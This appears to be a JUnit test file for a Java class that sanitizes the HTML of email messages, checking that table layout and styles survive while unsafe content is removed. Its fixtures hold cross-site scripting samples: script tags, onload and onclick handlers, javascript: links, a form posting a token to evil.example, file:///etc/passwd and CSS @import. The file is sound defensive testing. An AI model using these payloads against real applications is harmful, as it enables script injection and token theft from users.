package dev.cogitor.signal.web;

import org.junit.jupiter.api.Test;

import java.util.Set;

import static org.assertj.core.api.Assertions.assertThat;

/**
 * The HTML part of a message after it has been made safe to carry inside an authenticated application.
 *
 * <p>Two things have to hold at once, and each is the reason the other one is easy to get wrong: the layout a
 * mail template is built from has to survive, and nothing that could act on the reader's behalf may. The cases
 * below are therefore pairs - a table that must still be a table, a script that must be gone.
 */
class MailHtmlViewTest {

    private final MailHtmlView view = new MailHtmlView();

    @Test
    void keepsTheLayoutAMailTemplateIsBuiltFrom() {
        String html = """
                <html><body>
                <table width="600" cellpadding="10" style="background:#ffffff">
                  <tr><td bgcolor="#f4f4f4" valign="top" colspan="2" style="font-size:14px">
                    <a href="https://example.org/job?utm=1">Apply</a>
                    <img src="https://cdn.example.org/logo.png" alt="Logo" width="40">
                  </td></tr>
                </table>
                </body></html>
                """;

        String rendered = view.render(7, html, Set.of());

        assertThat(rendered)
                .contains("width=\"600\"", "cellpadding=\"10\"", "bgcolor=\"#f4f4f4\"", "colspan=\"2\"")
                .contains("style=\"background:#ffffff\"", "style=\"font-size:14px\"")
                .contains("href=\"https://example.org/job?utm=1\"", "alt=\"Logo\"");
        // a link out of a mail body leaves the page on purpose, and takes no referrer with it
        assertThat(rendered).contains("target=\"_blank\"", "rel=\"noopener noreferrer nofollow\"",
                "referrerpolicy=\"no-referrer\"");
    }

    @Test
    void removesEverythingThatCouldActInsideTheApplication() {
        String html = """
                <html><head><style>body { color: seagreen; }</style><script>alert(1)</script></head>
                <body onload="steal()">
                <iframe src="https://evil.example/frame"></iframe>
                <form action="https://evil.example/collect" method="post"><input name="token"></form>
                <div onclick="steal()" style="color:#333333">Read me</div>
                <a href="javascript:alert(2)">click</a>
                </body></html>
                """;

        String rendered = view.render(7, html, Set.of());

        assertThat(rendered).doesNotContain("<script", "<style", "<iframe", "<form", "<input", "seagreen",
                "evil.example");
        assertThat(rendered).doesNotContain("onload", "onclick", "javascript:");
        // and the reason the markup is kept at all: the text and the layout of the message
        assertThat(rendered).contains("Read me").contains("style=\"color:#333333\"");
    }

    /**
     * A {@code cid:} reference is the sender pointing at a part of the same message, which is the only way an
     * attached picture can be shown. A reference to a part the message never carried is dropped rather than left
     * to fail, because a broken icon is not a picture.
     */
    @Test
    void pointsInlineReferencesAtThePartsThisMessageCarries() {
        String html = """
                <p><img src="cid:logo" alt="Company"></p>
                <p><img src="cid:absent" alt="Missing"></p>
                <table background="cid:logo"><tr><td>below</td></tr></table>
                """;

        String rendered = view.render(42, html, Set.of("logo", "a b/c"));

        assertThat(rendered).contains("/messages/42/inline?cid=logo");
        assertThat(rendered).doesNotContain("absent", "cid:");
    }

    /**
     * An identifier is written by the sender, and a space in it would end the URL at that space if it were put
     * into the markup raw. A slash is allowed inside a query value, so it stays readable.
     */
    @Test
    void encodesAnIdentifierThatIsNotAPathSegment() {
        String rendered = view.render(9, "<img src=\"cid:a b/c\">", Set.of("a b/c"));

        assertThat(rendered).contains("/messages/9/inline?cid=a%20b/c");
    }

    /**
     * Addresses that do not belong to the sender.
     *
     * <p>A reference without a scheme resolves against this application, so the pages it could reach are the
     * operator's own - which is exactly why the inline rewrite above writes an address itself rather than
     * trusting one it was given.
     */
    @Test
    void refusesAddressesThatDoNotBelongToTheSender() {
        String html = """
                <a href="/messages/1/eml">stored original</a>
                <a href="file:///etc/passwd">disk</a>
                <img src="images/tracker.gif">
                <a href="mailto:me@example.org">write back</a>
                <a href="tel:+15550100">call</a>
                <img src="data:image/png;base64,iVBORw0KGgo=" alt="tiny">
                """;

        String rendered = view.render(1, html, Set.of());

        assertThat(rendered).doesNotContain("/messages/1/eml", "file:", "images/tracker.gif");
        assertThat(rendered).contains("mailto:me@example.org", "tel:+15550100", "data:image/png;base64");
    }

    @Test
    void dropsAStyleThatReachesBeyondItsOwnElement() {
        String html = """
                <div style="background:url(javascript:alert(1))">one</div>
                <div style="@import url(https://evil.example/x.css)">two</div>
                <div style="color:#123456;padding:4px">three</div>
                """;

        String rendered = view.render(3, html, Set.of());

        assertThat(rendered).doesNotContain("javascript", "@import", "evil.example");
        assertThat(rendered).contains("style=\"color:#123456;padding:4px\"");
    }

    @Test
    void aMessageWithoutAnHtmlPartHasNothingToRender() {
        assertThat(view.render(1, null, Set.of())).isEmpty();
        assertThat(view.render(1, "   ", Set.of())).isEmpty();
    }

    @Test
    void keepsTheTextOfTheMessageIntact() {
        String rendered = view.render(1, "<p>5 &lt; 6 &amp; 7 — <b>bold</b></p>", Set.of());

        assertThat(rendered).contains("5 &lt; 6 &amp; 7").contains("<b>bold</b>");
    }
}
